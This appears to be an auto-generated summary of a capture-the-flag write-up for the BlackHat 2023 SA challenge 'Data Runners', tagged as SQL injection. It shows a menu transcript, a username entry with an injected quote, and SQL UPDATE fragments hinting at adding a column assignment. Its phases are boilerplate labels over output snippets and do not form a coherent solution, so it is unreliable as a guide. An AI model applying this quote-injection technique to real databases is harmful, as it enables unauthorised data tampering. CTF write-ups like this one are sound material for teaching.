# Data Runners

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-420855782379F411`
> Repository: JawadPy/BlackHat-2023-SA
> Original path: Data Runners/solution/README.md
> Source: https://github.com/JawadPy/BlackHat-2023-SA/blob/5555f4170e05d085347087ee860a26273d07e08b/Data%20Runners/solution/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** BlackHat 2023 SA
**Difficulty:** 

## Description

Public blackhat 2023 sa write-up for Data Runners.

## Concept

Public blackhat 2023 sa write-up for Data Runners.

## Objective

Reproduce the documented solution for Data Runners and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
Welcome to Accounts Management DB System
1. Manage Accounts
2. Exit
>>
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
Current users are:
1 - flag
2 - user
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
Username: user
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
Username: user '
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
UPDATE username = "XX" WHERE id = 0

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
UPDATE username = 'xx', username = 'YY' WHERE id = 0

## Source

- Repository: `JawadPy/BlackHat-2023-SA`
- Path: `Data Runners/solution/README.md`
- Commit: `5555f4170e05d085347087ee860a26273d07e08b`
- URL: https://github.com/JawadPy/BlackHat-2023-SA/blob/5555f4170e05d085347087ee860a26273d07e08b/Data%20Runners/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
